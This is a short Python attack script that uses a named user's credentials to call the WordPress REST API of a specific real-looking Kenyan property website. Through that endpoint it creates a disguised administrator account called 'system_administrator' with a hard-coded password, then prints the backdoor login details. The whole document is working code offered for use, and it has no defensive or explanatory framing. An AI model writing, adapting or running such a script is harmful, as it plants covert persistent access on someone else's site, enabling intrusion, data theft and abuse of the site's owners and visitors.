#!/usr/bin/env python3
"""
Create hidden admin user via REST API
"""

import requests
import base64
import json

target = "https://www.tysons.co.ke/properties"
username = "esanya"
password = "YOUR_PASSWORD"  # Replace with actual password

# Base64 encode credentials
auth = base64.b64encode(f"{username}:{password}".encode()).decode()

# Create hidden admin user
payload = {
    "username": "system_administrator",
    "email": "admin@system.internal",
    "password": "SuperSecure@2024!",
    "roles": ["administrator"],
    "first_name": "System",
    "last_name": "Admin"
}

response = requests.post(
    f"{target}/wp-json/wp/v2/users",
    headers={
        "Authorization": f"Basic {auth}",
        "Content-Type": "application/json"
    },
    json=payload
)

if response.status_code == 201:
    print("[+] Hidden admin created!")
    print(f"    Username: system_administrator")
    print(f"    Password: SuperSecure@2024!")
    print(f"    Login: {target}/wp-admin/")
else:
    print(f"[-] Failed: {response.status_code}")
    print(response.text)
